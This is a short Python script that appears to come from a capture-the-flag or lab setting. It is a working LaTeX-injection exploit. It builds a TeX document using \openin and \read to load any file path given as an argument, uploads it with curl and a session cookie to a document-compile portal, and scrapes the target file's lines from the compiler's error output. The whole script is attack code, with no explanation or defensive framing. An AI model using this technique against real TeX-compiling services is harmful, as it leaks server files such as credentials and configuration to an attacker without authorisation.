#!/usr/bin/env python3
import sys, re, html, subprocess
FILE = sys.argv[1]; N = int(sys.argv[2])
reads = "".join("\\read15 to\\line\n" for _ in range(N))
tex = "\\documentclass{article}\n\\begin{document}\n" + f"\\openin15={FILE}\n" + reads + "\\showthe\\line\n\\end{document}\n"
open("probe.tex", "w").write(tex)
r = subprocess.run(["curl", "-s", "-m", "60", "-b", "cookies.txt", "-X", "POST",
    "http://portal.ashenroot.ulfr/submit.php", "-F", "tex_file=@probe.tex;type=text/plain",
    "-F", "title=Probe", "-F", "doc_type=article", "-F", "wrap_template=on"], capture_output=True, text=True)
t = html.unescape(r.stdout)
m = re.search(r'<pre[^>]*>(.*?)</pre>', t, re.S)
log = re.sub(r'<[^>]+>', '', m.group(1)) if m else t
i = log.find("\\line ->")
if i < 0:
    print("NOTFOUND"); sys.exit(0)
seg = log[i+8:i+2000].split("\n!")[0].split("\nl.")[0].strip()
# first char consumed by the control word display
print(seg.replace("\n", " ").strip()[:250])
